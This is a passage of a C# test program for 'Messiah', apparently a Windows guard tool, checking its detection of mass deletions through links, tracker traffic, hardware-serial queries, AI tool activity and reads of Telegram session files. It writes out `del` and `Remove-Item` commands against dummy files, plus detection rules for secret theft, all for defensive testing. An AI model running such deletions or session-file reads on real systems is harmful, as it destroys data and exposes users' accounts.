// Quick checks of the guard's decisions: dotnet run --project tools\Tests
// Made-up processes, files and connections go through the real code, on a throw-away folder. Nothing on this
// computer is watched, stopped or changed, and nothing goes to the network.
using System.Text;
using Messiah;
using Messiah.Core;

Console.OutputEncoding = Encoding.UTF8;
if (args is ["--model", ..]) // started by a check below, in the place of the program that loads a model
{
    ModelTests.Pretend(args);
    return 0;
}
var output = Console.Out;
var temp = Path.Combine(Path.GetTempPath(), "messiah-tests-" + Environment.ProcessId);
Directory.CreateDirectory(temp);
Paths.UseTestFolder(temp);
var failed = 0;
var pid = 5_000_000; // far above the numbers Windows gives
var docs = People.PersonalRoots.First(r => r.Label == "Документи").Root + @"\messiah-test\";
const string Out1 = "203.0.113.5", Out2 = "203.0.113.6"; // addresses reserved for examples
Names.Remember(Out1, "one.example");
Names.Remember(Out2, "two.example");
var windows = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
var programs = Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles);
var signedBy = new Dictionary<string, string?>(StringComparer.OrdinalIgnoreCase);
var realSigner = Trust.SignerOf;
Trust.SignerOf = path => signedBy.GetValueOrDefault(path);

// What Messiah records is for administrators and Windows only, also what was there before it was closed.
void DataIsClosed()
{
    var dir = Directory.CreateDirectory(Path.Combine(temp, "closed"));
    var old = Path.Combine(dir.CreateSubdirectory("logs").FullName, "old.log");
    File.WriteAllText(old, "x");
    bool OnlyThem(System.Security.AccessControl.FileSystemSecurity s) =>
        s.GetAccessRules(true, true, typeof(System.Security.Principal.SecurityIdentifier)).Cast<System.Security.AccessControl.AuthorizationRule>()
            .Select(r => r.IdentityReference.Value).Distinct().Order().SequenceEqual(new[] { "S-1-5-18", "S-1-5-32-544" });
    // Another folder, left open on purpose.
    static System.Security.AccessControl.DirectorySecurity Opened(DirectoryInfo beside)
    {
        var open = Directory.CreateTempSubdirectory("messiah-open-");
        try { Paths.Close(open.FullName, readable: true); return open.GetAccessControl(); }
        finally { open.Delete(); }
    }
    Paths.Close(dir.FullName);
    try
    {
        Check("data: the folder is for Windows and administrators only", OnlyThem(dir.GetAccessControl()));
        Check("data: can be left open to read", !OnlyThem(Opened(dir)));
        if (!Paths.IsElevated())
        {
            var word = Path.GetTempFileName();
            Check("data: but not by a file an ordinary program put there", !Paths.PutByAdmin(word));
            File.Delete(word);
        }
        Check("data: only by one of an administrator or Windows", Paths.PutByAdmin(Path.Combine(Environment.SystemDirectory, "drivers", "etc", "hosts")) && !Paths.PutByAdmin(Path.Combine(dir.FullName, "none")));
        Check("data: so is a file that was in it before", OnlyThem(new FileInfo(old).GetAccessControl()));
        if (!Paths.IsElevated())
        {
            var read = true;
            try { File.ReadAllText(old); } catch (UnauthorizedAccessException) { read = false; }
            Check("data: an ordinary program cannot read it", !read);
            Paths.UseTestFolder(dir.FullName);
            Check("data: and a command says so", !Paths.CanRead());
            Paths.UseTestFolder(temp);
        }
        Check("data: a folder that is open can be read", Paths.CanRead());
    }
    finally
    {
        var open = new System.Security.AccessControl.DirectorySecurity();
        open.SetAccessRuleProtection(false, false);
        dir.SetAccessControl(open);
    }
}

void Check(string what, bool ok)
{
    if (!ok) failed++;
    output.WriteLine($"{(ok ? "ok  " : "FAIL")}  {what}");
}

if (args is ["--load", var runner, var modelFile])
{
    await ModelTests.Load(runner, modelFile);
    return 0;
}
if (args is ["--know", var copy, ..])
    return args.Contains("--ask") ? KnowProbe.Ask(copy, args[2], args[3], args.Skip(5).ToArray()) : KnowProbe.Run(copy, args.Length > 2 ? args[2] : "brave.exe");
if (args is ["--jobs", var jobsCopy]) // what the signals list makes of a copy of a real database
    return JobTests.Look(jobsCopy);
if (args.Contains("--load-look"))
    return LoadTests.Look();
if (args.Contains("--no-memory"))
    return MemoryTests.Child();
if (args.Contains("--live-keys"))
    return KeysProbe.Run(args.SkipWhile(a => a != "--live-keys").Skip(1).FirstOrDefault(), temp);
if (args.Contains("--live-scan"))
    return RefusedProbe.Run();

// The lock and the waiting bait with Windows' own events. Needs an administrator, and ends by undoing everything:
//   dotnet run --project tools\Tests -- --live-lock
if (args.Contains("--live-lock"))
    return LockProbe.Run(temp);

// Real files and Windows' own events, for what made-up ones cannot show. Needs an administrator:
//   dotnet run --project tools\Tests -- --live
// Makes its own dummy project and a link to it, deletes the dummy files through the link, and removes both.
if (args.Contains("--live"))
{
    var id = Guid.NewGuid().ToString("N")[..8];
    var real = Path.Combine(Environment.GetEnvironmentVariable("PUBLIC")!, "messiah-live-" + id);
    var link = Path.Combine(temp, "clean-me");
    try
    {
        if (!new System.Security.Principal.WindowsPrincipal(System.Security.Principal.WindowsIdentity.GetCurrent()).IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator))
        {
            Console.WriteLine("Run this from PowerShell opened as administrator.");
            return 2;
        }
        void Shell(string exe, string line)
        {
            using var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(exe, line) { CreateNoWindow = true, UseShellExecute = false, RedirectStandardOutput = true })!;
            p.WaitForExit();
        }
        void Fill(string folder)
        {
            Directory.CreateDirectory(Path.Combine(real, folder));
            for (var i = 0; i < 30; i++) File.WriteAllText(Path.Combine(real, folder, $"dummy{i}.txt"), "x");
        }
        foreach (var folder in new[] { "one", "two" }) Fill(folder);
        File.WriteAllText(Path.Combine(real, "package.json"), "{}");
        Directory.CreateDirectory(link);
        Shell("cmd.exe", $"/c mklink /J \"{link}\\art\" \"{real}\"");
        Projects.TempFolders = () => new[] { temp };
        var store = new Store(Path.Combine(temp, "live.db"));
        var config = new Config { LearningDays = 0 };
        using var etw = new EtwMonitor(new SignalBus(store, () => config), store, new Guard(() => config), () => config) { Session = "Messiah-Live-Check" };
        new Thread(() => { try { etw.Run(); } catch (Exception e) { output.WriteLine(e.Message); } }) { IsBackground = true }.Start();
        Thread.Sleep(4000);
        Shell("cmd.exe", $"/c del /q \"{link}\\art\\one\\*.txt\"");
        Shell("powershell.exe", $"-NoProfile -Command \"Remove-Item -Path '{link}\\art\\two\\*.txt'\"");
        Thread.Sleep(9000);
        var told = store.Signals(0, 0, 500, 0, true).Where(s => (string)s["kind"]! == "mass-change" && Lang.Pick((string)s["what"]!, "en").Contains(real, StringComparison.OrdinalIgnoreCase)).ToList();
        Check("the dummy files are gone", !Directory.EnumerateFiles(real, "dummy*", SearchOption.AllDirectories).Any());
        Check("deleted with del, through a link: told", told.Any(s => (string)s["process"]! == "cmd.exe"));
        Check("deleted by PowerShell, through a link: told", told.Any(s => (string)s["process"]! == "powershell.exe"));
        Check("the signal names the link", told.Count > 0 && told.All(s => Lang.Pick((string)s["what"]!, "en").Contains(link, StringComparison.OrdinalIgnoreCase)));
        etw.Stop();
        store.Dispose();
    }
    finally
    {
        // The link first, by itself: never through it.
        try { Directory.Delete(Path.Combine(link, "art")); } catch { }
        Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
        if (!Path.Exists(Path.Combine(link, "art")))
            foreach (var folder in new[] { temp, real })
                try { Directory.Delete(folder, true); } catch { }
    }
    Console.WriteLine(failed == 0 ? "\nLive check passed." : $"\n{failed} live checks FAILED.");
    return failed == 0 ? 0 : 1;
}

Dictionary<string, object?>? last = null; // the newest signal counted by the test that runs now

void With(Action<EtwMonitor, Func<string, Severity, int>> test)
{
    var store = new Store(Path.Combine(temp, Guid.NewGuid().ToString("N") + ".db"));
    var config = new Config { LearningDays = 0 };
    // Every signal counts here: the pause between equal ones is not what is being checked.
    var bus = new SignalBus(store, () => config);
    using (var etw = new EtwMonitor(bus, store, new Guard(() => config), () => config))
        test(etw, (kind, sev) =>
        {
            var found = store.Signals(0, 0, 500, 0, true).Where(s => (string)s["kind"]! == kind && (long)s["severity"]! == (long)sev).ToList();
            last = found.MaxBy(s => (long)s["id"]!);
            return found.Count;
        });
    store.Dispose();
}

int Start(EtwMonitor e, int parent, string image, string command = "x")
{
    e.Started(++pid, parent, image, command, DateTime.Now, isNew: true);
    return pid;
}

if (Paths.IsElevated()) // an administrator is let in everywhere, so these checks would prove nothing
{
    Console.WriteLine("Run the checks without administrator rights: tools\\Tests\\Run-Ordinary.ps1");
    return 2;
}
try
{
    Console.SetOut(TextWriter.Null); // the made-up signals are not news

    // --- Memory: ended processes are let go ---
    With((e, _) =>
    {
        var top = Start(e, 0, @"C:\Apps\longrunner.exe");
        for (var i = 0; i < 20_000; i++)
        {
            var shell = Start(e, top, @"C:\Apps\shell.exe");
            var tool = Start(e, shell, @"C:\Apps\tool.exe");
            if (i % 2 == 0) { e.Stopped(tool, DateTime.Now); e.Stopped(shell, DateTime.Now); }
            else { e.Stopped(shell, DateTime.Now); e.Stopped(tool, DateTime.Now); } // the parent ends first
        }
        Check($"40 000 ended processes leave nothing behind (held: {e.Held()})", e.Held() == 1);
        for (var i = 0; i < 500; i++)
        {
            var p = Start(e, top, @"C:\Apps\tool.exe");
            e.OnSend(p, Out1, 443, 10);
            e.Stopped(p, DateTime.Now);
        }
        Check("a program that did something is kept for a while", e.Held() == 501);
        e.Forget(DateTime.Now.AddMinutes(1));
        Check($"and then let go (held: {e.Held()})", e.Held() == 1);
        e.Started(top, 0, @"C:\Apps\longrunner.exe", "x", DateTime.Now, isNew: false);
        Check("a restarted event stream does not lose what is known", e.Find(top)!.TreeSent == 5000);
    });

    // --- Whose the addresses are, and who tracks ---
    {
        string Gz(string name, string text)
        {
            var path = Path.Combine(temp, name);
            using var to = new System.IO.Compression.GZipStream(File.Create(path), System.IO.Compression.CompressionLevel.Fastest);
            to.Write(System.Text.Encoding.UTF8.GetBytes(text));
            return path;
        }
        string Names(string text) { var path = Path.Combine(temp, "names.new"); File.WriteAllText(path, text); return path; }
        const string v4 = "192.0.2.0\t192.0.2.127\t64500\tUS\tEXAMPLENET - Example Cloud, Inc.\n192.0.2.128\t192.0.2.255\t0\tNone\tNot routed\n203.0.113.0\t203.0.113.255\t64501\tBG\tEXAMPLE-AS1 Example Mail EOOD\n";
        const string v6 = "2001:db8::\t2001:db8:0:ffff:ffff:ffff:ffff:ffff\t64500\tUS\tEXAMPLENET - Example Cloud, Inc.\n2001:db8:1::\tffff::\t0\tNone\tNot routed\n";
        const string names = "! comment\n||track.example^\n||count.example^$third-party\n||shop.example^$domain=other.example\n||news.example/pixel\n||pics.example^$image\n@@||good.example^\n";
        System.Net.IPAddress ip(string a) => System.Net.IPAddress.Parse(a);
        Check("no lists yet: nobody is known", Owners.Of(ip("192.0.2.5")) == null && !Owners.IsTracker("track.example"));
        var earlier = Path.Combine(Paths.DataDir, "owners", "owners.bin");
        Directory.CreateDirectory(Path.GetDirectoryName(earlier)!);
        File.WriteAllBytes(earlier, System.Text.Encoding.ASCII.GetBytes("MSO1").Concat(new byte[60]).ToArray());
        Owners.Open();
        Check("a list made by an earlier version is dropped, to be made anew", !Owners.Ready && !File.Exists(earlier));
        Owners.Install(Gz("a4", v4), Gz("a6", v6), Names(names), least: 5);
        Check("an address has its owner and country", Owners.Of(ip("192.0.2.5")) is { Name: "Example Cloud", Country: "US" } && Owners.Of(ip("203.0.113.255")) is { Name: "Example Mail", Country: "BG" });
        Check("the same address written as IPv6, and a real IPv6 one", Owners.Of(ip("::ffff:192.0.2.5"))?.Name == "Example Cloud" && Owners.Of(ip("2001:db8::7"))?.Name == "Example Cloud");
        Check("nobody's addresses stay nobody's", new[] { "192.0.2.200", "198.51.100.1", "10.0.0.1", "255.255.255.255", "2001:db8:1::1" }.All(a => Owners.Of(ip(a)) == null));
        Check("trackers by name, with everything under it", Owners.IsTracker("track.example") && Owners.IsTracker("a.b.count.example") && Owners.IsTracker("x.telemetry.maker.example"));
        Check("not a tracker: a like name, one page, one other site, an exception", !new[] { "mytrack.example", "example", "shop.example", "news.example", "pics.example", "good.example", "" }.Any(Owners.IsTracker));
        Check("the handle before a company name is left out", Owners.Company("A1XX_NET A1 Example EAD") == "A1 Example" && Owners.Company("A1XX A1 Example EAD") == "A1 Example" && Owners.Company("EXAMPLE-AS1 Example Mail EOOD") == "Example Mail" && Owners.Company("EXAMPLENET - Example Cloud, Inc.") == "Example Cloud");
        var kept = false;
        try { Owners.Install(Gz("b4", v4), Gz("b6", v6), Names("nothing"), least: 1000); } catch (InvalidDataException) { kept = true; }
        Check("a list that is cut short is not taken", kept && Owners.Of(ip("192.0.2.5"))?.Name == "Example Cloud");

        With((e, count) =>
        {
            using var store = new Store(Path.Combine(temp, "talks.db"));
            var app = Start(e, 0, @"C:\Apps\talker.exe");
            Messiah.Core.Names.Remember("192.0.2.9", "www.track.example");
            Messiah.Core.Names.Remember("203.0.113.9", "metrics.shop.example", leadsToTracker: true);
            e.OnSend(app, "192.0.2.5", 443, 1000);
            e.OnReceive(app, ip("192.0.2.5"), null, 300);
            e.OnSend(app, "192.0.2.9", 443, 50);
            e.OnSend(app, "203.0.113.9", 443, 70);
            e.OnSend(app, "198.51.100.1", 443, 7);
            e.OnSend(app, "192.168.77.5", 443, 5000);
            e.OnReceive(app, ip("192.168.77.2"), ip("203.0.113.8"), 11); // this computer's end first
            e.Traffic.Save(store, now: true);
            var rows = store.Talks(DateTime.Today, new[] { @"c:\apps\talker.exe" });
            Check("what went to each company", rows.Where(r => r.Owner == "Example Cloud").Sum(r => r.Sent) == 1050 && rows.Where(r => r.Owner == "Example Cloud").Sum(r => r.Received) == 300);
            Check("an unknown owner is said to be unknown; home is not counted", rows.Where(r => r.Owner == "").Sum(r => r.Sent) == 7 && rows.Sum(r => r.Sent) == 1127);
            Check("the other end is the one that counts", rows.Where(r => r.Owner == "Example Mail" && r.Tracker == "").Sum(r => r.Received) == 11);
            Check("a tracker, also behind a name of the site itself", rows.Where(r => r.Tracker != "").Select(r => r.Tracker).Order().SequenceEqual(new[] { "metrics.shop.example", "www.track.example" }));
            Check("counted for the Traffic page", store.TrackersByProgram(DateTime.Today)[@"c:\apps\talker.exe"] == 2);
            string[] talker = { @"c:\apps\talker.exe" }, brave = { @"c:\apps\brave.exe" };
            Messiah.Core.Names.Remember("192.0.2.20", "api.files.example");
            Messiah.Core.Names.Remember("192.0.2.21", "secret-hobby.example", byBrowser: true);
            Messiah.Core.Names.Remember("203.0.113.21", "stats.secret-hobby.example", leadsToTracker: true, byBrowser: true);
            var browser = Start(e, 0, @"C:\Apps\brave.exe");
            foreach (var who in new[] { app, browser })
                foreach (var to in new[] { "192.0.2.20", "192.0.2.21", "203.0.113.21" })
                    e.OnSend(who, to, 443, 10);
            e.Traffic.Save(store, now: true);
            Check("the sites of a program under the company", store.Sites(DateTime.Today, talker).Any(s => s is { Owner: "Example Cloud", Country: "US", Site: "files.example", N: 10 }));
            Check("sites opened in a browser are written nowhere", store.Sites(DateTime.Today, brave).Count == 0 && !store.Sites(DateTime.Today, talker).Any(s => s.Site.Contains("hobby")) &&
                !store.Talks(DateTime.Today, talker.Concat(brave)).Any(r => r.Tracker.Contains("hobby")) && store.Talks(DateTime.Today, brave).Any(r => r.Tracker == "*"));
            Check("a site is the end of the name", Messiah.Core.Names.Site("192.0.2.20") == "files.example" && Messiah.Core.Names.Site("192.0.2.77") == null);
            Provider.Set(new("Example Mail", "BG"));
            var view = System.Text.Json.JsonSerializer.Serialize(e.Traffic.With(store, 1, brave, true));
            Provider.Set(null);
            Check("your provider is marked, a browser is said to be one", view.Contains("\"Browser\":true") && view.Split("\"Provider\":true").Length == 2);
            // The other way round: a company and the programs that talked to it.
            var firms = System.Text.Json.JsonSerializer.SerializeToNode(e.Traffic.Companies(store, 1, true))!["Companies"]!.AsArray();
            var cloud = firms.Single(c => (string?)c!["Owner"] == "Example Cloud")!;
            Check("a company with the programs that talk to it", cloud["Programs"]!.AsArray().Select(p => (string?)p!["Name"]).Order().SequenceEqual(new[] { "brave.exe", "talker.exe" }) &&
                cloud["Programs"]!.AsArray().Sum(p => (long)p!["Sent"]!) == (long)cloud["Sent"]!);
            Check("its sites, but not those of a browser", cloud["Sites"]!.AsArray().Any(s => (string?)s == "files.example") && !cloud.ToJsonString().Contains("hobby"));
            Check("an unknown company is there too", firms.Any(c => (string?)c!["Owner"] == ""));
            store.AddTraffic(new DateTime(2026, 5, 3), new[] { (@"c:\apps\may.exe", @"C:\Apps\may.exe", 5L, 6L, 0L, 0L) });
            string[] Of(string only) => System.Text.Json.JsonSerializer.SerializeToNode(e.Traffic.View(store, 366, null, only))!["Programs"]!.AsArray().Select(p => (string)p!["program"]!).ToArray();
            Check("the programs of one day and of one month", Of("2026-05-03").SequenceEqual(new[] { @"c:\apps\may.exe" }) && Of("2026-05").Length == 1 && Of("2026-05-04").Length == 0 && !Of(DateTime.Today.ToString("yyyy-MM-dd")).Contains(@"c:\apps\may.exe"));
            Check("anything else is not a period", Traffic.Period("2026-13-40") == null && Traffic.Period("x") == null && Traffic.Period(null) == null);
            store.Clean(DateTime.Now.AddDays(40));
            Check("kept for a month", store.Sites(DateTime.Today, talker).Count == 0 && store.Talks(DateTime.Today, new[] { @"c:\apps\talker.exe" }).Count == 0);
        });
    }

    const string telegram = @"C:\Users\Ivan\AppData\Roaming\Telegram Desktop\tdata\";
    Check("the icons of Telegram's menu are not its session", Rules.Secret(telegram + @"temp\quit_1.ico", "RuntimeBroker.exe") == null);
    Check("everything else of it is, also in that folder", new[] { "key_datas", @"D877F783D5D3EF8C\maps", @"temp\copy", "a.ico" }.All(f => Rules.Secret(telegram + f, "RuntimeBroker.exe") != null));
    PeekTests.Run(Check, Start, temp, signedBy);

    // --- Who asks for the computer's numbers ---
    {
        const string ask = @"Start IWbemServices::ExecQuery - ROOT\CIMV2 : ";
        Check("a question for the disk's serial number", Asks.What(ask + "SELECT SerialNumber FROM Win32_DiskDrive WHERE Index=0") == "disk" && Asks.What(ask + "select Model, serialnumber from win32_diskdrive") == "disk");
        Check("a question for the computer's number", Asks.What(ask + "SELECT UUID FROM Win32_ComputerSystemProduct") == "computer" && Asks.What(ask + "SELECT * FROM Win32_BIOS") == "computer");
        Check("the processor's number, but not its name", Asks.What(ask + "SELECT ProcessorId FROM Win32_Processor") == "processor" && Asks.What(ask + "Select Name From Win32_Processor") == null && Asks.What(ask + "SELECT * FROM Win32_Processor") == null);
        Check("other questions about the computer do not count", new[] { "SELECT Model FROM Win32_DiskDrive", "select ChassisTypes from Win32_SystemEnclosure", "Select BIOSVersion From Win32_BIOS", "SELECT * FROM Win32_ComputerSystem", "SELECT * FROM MSFT_NetAdapter", "" }.All(q => Asks.What(ask + q) == null));
        Check("a number only in the condition is not asked for", Asks.What(ask + "SELECT Model FROM Win32_DiskDrive WHERE SerialNumber='x'") == null);
        Check("listed without a question", Asks.What(@"Start IWbemServices::CreateInstanceEnum - root\cimv2 : Win32_BaseBoard") == "computer" && Asks.What(@"Start IWbemServices::GetObject - root\cimv2 : Win32_DiskDrive") == null
            && Asks.What(@"Start IWbemServices::GetObject - root\cimv2 : Win32_DiskDrive.DeviceID=""x""") == "disk");

        With((e, count) =>
        {
            using var store = new Store(Path.Combine(temp, "asks.db"));
            var app = Start(e, 0, @"C:\Apps\asker.exe");
            var asks = new Asks();
            asks.Heard(app, ask + "SELECT SerialNumber FROM Win32_DiskDrive");
            asks.Heard(app, ask + "SELECT SerialNumber FROM Win32_DiskDrive");
            asks.Heard(app, ask + "SELECT Name FROM Win32_Processor");
            asks.Save(store, e.ImageOf);
            e.Stopped(app, DateTime.Now); // over before anyone looked who it was
            asks.Save(store, e.ImageOf, now: true);
            asks.Save(store, e.ImageOf, now: true);
            var rows = store.Asks(DateTime.Today, DateTime.Today);
            Check("counted for a program that has already ended, once", rows is [{ Program: @"c:\apps\asker.exe", Image: @"C:\Apps\asker.exe", What: "disk", Times: 2, Today: 2 }]);
            asks.Heard(app, ask + "SELECT SerialNumber FROM Win32_DiskDrive");
            asks.Save(store, e.ImageOf, now: true);
            Check("today and before are told apart", store.Asks(DateTime.Today, DateTime.Today.AddDays(1)) is [{ Times: 3, Today: 0 }]);
            Check("no signal for it", count("asks", Severity.Yellow) == 0 && store.Signals(0, 0, 10, 0, true).Count == 0);
            store.Clean(DateTime.Now.AddDays(40));
            Check("the questions are kept for a month", store.Asks(DateTime.Today, DateTime.Today).Count == 0);
        });
    }

    // --- AI tools ---
    {
        string? ToolId(string image, string command = "") => AiTools.Of(image, command)?.Id;
        string? Land(string image, string command = "") => AiTools.Of(image, command)?.Country;
        Check("tools of every part of the world are known", Land(@"C:\Users\a\AppData\Local\Programs\Trae CN\Trae CN.exe") == "CN" && Land(@"C:\Apps\Kimi\Kimi.exe") == "CN" && Land(@"C:\Apps\Qoder\Qoder.exe") == "CN" &&
            Land(@"C:\Program Files\nodejs\node.exe", @"node C:\npm\@qwen-code\qwen-code\cli.js") == "CN" && Land(@"C:\py\python.exe", "python -m mistral_vibe") == "FR" &&
            Land(@"C:\Apps\Junie\junie.exe") == "CZ" && Land(@"C:\py\python.exe", "python run.py --model pfnet/plamo-2") == "JP" && Land(@"C:\Apps\sakana-code\sakana.exe") == "JP" && Land(@"C:\Apps\Grok\Grok.exe") == "US");
        Check("Claude Code is told from Claude", ToolId(@"C:\Users\a\AppData\Roaming\Claude\claude-code\2.1\claude.exe") == "claude-code" && ToolId(@"C:\Users\a\.local\bin\claude.exe") == "claude-code" && ToolId(@"C:\Program Files\WindowsApps\Claude_1.2_x64__a\app\claude.exe") == "claude");
        Check("a part of another word is not a tool", new[] { @"C:\Tools\ngrok.exe", @"C:\Games\Goose Game\Game.exe", @"C:\Apps\films\player.exe", @"C:\Program Files\Cloudflare\Cloudflare WARP\Cloudflare WARP.exe", @"C:\Apps\portraex\a.exe" }.All(i => ToolId(i) == null));
        Check("a person's name is not a tool", ToolId(@"C:\Users\Claude\Desktop\game.exe") == null && ToolId(@"C:\Users\Devin\game.exe") == null && ToolId(@"C:\py\python.exe", @"python ""C:\Users\Gemini\a.py""") == null);
        Check("what was known before is still known", new[] { "claudette", "mycursor", "windsurfing", "copilots", "codex-cli", "openai-x", "ollamax", "LM Studio", "lmstudiox", "koboldcpp", "text-generationx", "langchains", "llama-server" }.All(n => ToolId($@"C:\Apps\{n}.exe") != null));
        Check("services by name, never by likeness", AiTools.Service("api.deepseek.com") is ("DeepSeek", "CN") && AiTools.Service("API.Mistral.ai")?.Country == "FR" && AiTools.Service("api.platform.preferredai.jp")?.Country == "JP" &&
            AiTools.Service("notdeepseek.com") == null && AiTools.Service("deepseek.com.example.org") == null && AiTools.Service("www.googleapis.com") == null && AiTools.Service(null) == null);

        const string py = @"C:\Python\python.exe";
        string? In(string folder, string command, string image = py) => AiTools.Of(image, command, () => folder)?.Id;
        Check("Python is known by the folder it works in", In(@"D:\AI\ComfyUI", "python main.py") == "comfyui" && In(@"D:\SillyTavern-1.13", "node server.js", @"C:\node\node.exe") == "sillytavern" && In(@"D:\koboldcpp", "python x.py", @"C:\Python\python3.12.exe") == "kobold");
        Check("your own project with a similar name is not a tool", In(@"D:\work\claude-notes", "python main.py") == null && In(@"D:\work\films", "python main.py") == null && In(@"C:\Users\Jan\work", "python main.py") == null && In(@"D:\AI\ComfyUI", "x", @"C:\Apps\editor.exe") == null);
        Check("a script is told by its whole path", AiTools.ScriptOf(py, "python main.py --x", @"D:\a") == @"script:d:\a\main.py" && AiTools.ScriptOf(py, @"python -u ""D:\my tool\Run.py""", "") == @"script:d:\my tool\run.py" &&
            AiTools.ScriptOf(py, "python -m server", @"D:\a") == @"script:d:\a\-m server" && AiTools.ScriptOf(py, "python main.py", "") == null && AiTools.ScriptOf(py, "python -c \"print(1)\"", @"D:\a") == null && AiTools.ScriptOf(py, "python", @"D:\a") == null);
        AiTools.Mark(new[] { @"script:d:\a\main.py" });
        Check("marking one script marks only it", In(@"D:\a", "python main.py --port 1") == @"script:d:\a\main.py" && In(@"D:\b", "python main.py") == null && In(@"D:\a", "python other.py") == null && AiTools.ById(@"script:d:\a\main.py").Name == "main.py · a");
        AiTools.Mark(Array.Empty<string>());
        {
            var work = Path.Combine(temp, "работна папка");
            Directory.CreateDirectory(work);
            using var there = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd.exe", "/k") { WorkingDirectory = work, CreateNoWindow = true, RedirectStandardInput = true, RedirectStandardOutput = true })!;
            Thread.Sleep(300);
            var found = Native.WorkingFolder(there.Id);
            there.Kill();
            there.WaitForExit();
            Check($"Windows tells the folder a process works in ({found})", found.Equals(work, StringComparison.OrdinalIgnoreCase) && Native.WorkingFolder(there.Id) == "" && Native.WorkingFolder(-5) == "");
        }

        With((e, count) =>
        {
            var store = e.Bus.Store;
            var game = Path.Combine(temp, "aiwork", "game");
            Directory.CreateDirectory(game);
            File.WriteAllText(Path.Combine(game, "package.json"), "{}");
            // The folders for tests lie in a temporary folder, which is not counted: the names come from another place.
            const string there = @"F:\no-such-disk\game\src";
            var tool = Start(e, 0, @"C:\Users\a\.local\bin\claude.exe");
            var node = Start(e, tool, @"C:\Program Files\nodejs\node.exe", "node build.js");
            var other = Start(e, 0, @"C:\Apps\editor.exe");
            var browser = Start(e, tool, @"C:\Program Files\BraveSoftware\brave.exe", "brave.exe https://example.org");
            var driven = Start(e, tool, @"C:\Program Files\BraveSoftware\brave.exe", "brave.exe --headless");
            var written = e.Work.Written;
            e.Work.Written = f => f.StartsWith(there) || written(f);
            e.OnChange(node, @"F:\no-such-disk\gone\asked-for.js", "write");
            e.Work.Opened(20, tool, People.PersonalRoots[0].Root + "desktop.ini", tells: true); e.Work.Read(20);
            e.Work.Opened(1, node, there + @"\a.js", tells: true); e.Work.Read(1); e.Work.Closed(1, 11);
            e.Work.Opened(2, node, there + @"\a.js", tells: true); e.Work.Read(2);
            e.Work.Opened(3, node, there + @"\only-opened.js", tells: true); e.Work.Closed(3, 13); e.Work.Read(3);
            e.Work.Opened(4, tool, there + @"\mapped.js", tells: true); e.Work.Mapped(tool, 14); e.Work.Closed(4, 14);
            e.Work.Opened(5, tool, @"F:\no-such-disk\game\node_modules\x\i.js", tells: true); e.Work.Read(5);
            e.Work.Opened(6, other, there + @"\b.js", tells: true); e.Work.Read(6);
            e.OnChange(node, there + @"\a.js", "write"); e.OnChange(node, there + @"\a.js", "write"); e.OnChange(other, there + @"\b.js", "write");
            e.OnChange(tool, there + @"\old.js", "delete");
            e.NewFile(there + @"\made.js"); e.OnChange(tool, there + @"\made.js", "delete");
            Names.Remember("203.0.113.77", "api.deepseek.com");
            e.OnSend(node, "203.0.113.77", 443, 5000); e.OnSend(tool, "192.168.77.4", 443, 900); e.OnSend(browser, "203.0.113.77", 443, 70_000); e.OnSend(driven, "203.0.113.77", 443, 30);
            e.OnSend(other, "203.0.113.77", 443, 40);
            e.Work.Raised("claude-code", 1);
            e.Work.Save(store, now: true); e.Traffic.Save(store, now: true);
            var rows = store.Ai(DateTime.Today);
            long N(string kind, string id = "claude-code") => rows.Where(r => r.Kind == kind && r.Tool == id).Sum(r => r.N);
            Check($"AI: files are read once a day, not when only opened, nor packages ({N("read")})", N("read") == 2);
            Check("AI: changed and deleted, but not what was made a moment ago", N("changed") == 1 && N("deleted") == 1);
            var old = Path.Combine(game, "old.txt");
            File.WriteAllText(old, "x");
            Check("AI: a file just written is a change", written(old));
            File.SetLastWriteTimeUtc(old, DateTime.UtcNow.AddDays(-3)); File.SetCreationTimeUtc(old, DateTime.UtcNow.AddDays(-3));
            Check("AI: one that is not there, or was not touched, is no change", !written(old) && !written(old + ".gone") && !written(@"F:\no-such-disk\x.js"));
            var disk = System.Diagnostics.Stopwatch.StartNew();
            for (var i = 0; i < 2000; i++) written(old);
            Check($"AI: asking the disk is quick (2000 files in {disk.ElapsedMilliseconds} ms)", disk.ElapsedMilliseconds < 1500);
            Check("AI: the small settings file of a folder is not reading your folder", !rows.Any(r => r.Place.StartsWith("m:")));
            Check("AI: the service it sends to, with its country; home is not counted", rows.Where(r => r.Kind == "sent").ToList() is [{ Place: "DeepSeek|CN", N: 5030 }]);
            Check("AI: your own browser is not its work, one it drives is", e.Work.Tool(browser) == null && e.Work.Tool(driven) == "claude-code");
            Check("AI: what it started", rows.Where(r => r.Kind == "ran").Select(r => r.Place).Order().SequenceEqual(new[] { "brave.exe", "node.exe" }));
            Check("AI: nothing is written about other programs", rows.Where(r => r.Kind != "service").All(r => r.Tool == "claude-code"));
            Check("AI: a program that talks to a service is suggested, a browser is not", rows.Where(r => r.Kind == "service").ToList() is [{ Tool: @"C:\Apps\editor.exe", Place: "DeepSeek|CN" }]);
            Check("AI: folders by project and place", AiWork.Place(@"F:\no-such-disk\game\src", new(StringComparer.OrdinalIgnoreCase)) == @"o:F:\no-such-disk" && AiWork.Place(game, new(StringComparer.OrdinalIgnoreCase) { [Path.GetTempPath().TrimEnd('\\')] = false }) == "p:" + game &&
                AiWork.Place(People.PersonalRoots[0].Root + @"no-such\deep\er", new(StringComparer.OrdinalIgnoreCase)) == "m:" + People.PersonalRoots[0].Root + "no-such");
            Check("AI: without telling opened from read, opened counts", Again(() => { e.Work.Opened(9, tool, there + @"\guess.js", tells: false); }, "read") == 3);
            e.OnChange(node, there + @"\a.js", "write");
            Check("AI: the same file again after a save is still one", Again(() => { }, "changed") == 1);
            AiTools.Mark(new[] { @"c:\apps\editor.exe" });
            e.TellAiAgain();
            Check("AI: a marked program is counted from then on, also when it runs already", e.Work.Tool(other) == @"c:\apps\editor.exe" && AiTools.ById(@"c:\apps\editor.exe").Name == "editor" && !AiWork.MayBeTool(@"C:\Apps\editor.exe"));
            AiTools.Mark(Array.Empty<string>());
            e.TellAiAgain();
            Check("AI: and no longer when taken back", e.Work.Tool(other) == null);
            Check("AI: a browser, a script host or Windows itself cannot be marked", !new[] { @"C:\X\chrome.exe", @"C:\X\python.exe", Environment.GetFolderPath(Environment.SpecialFolder.Windows) + @"\notepad.exe" }.Any(AiWork.MayBeTool));
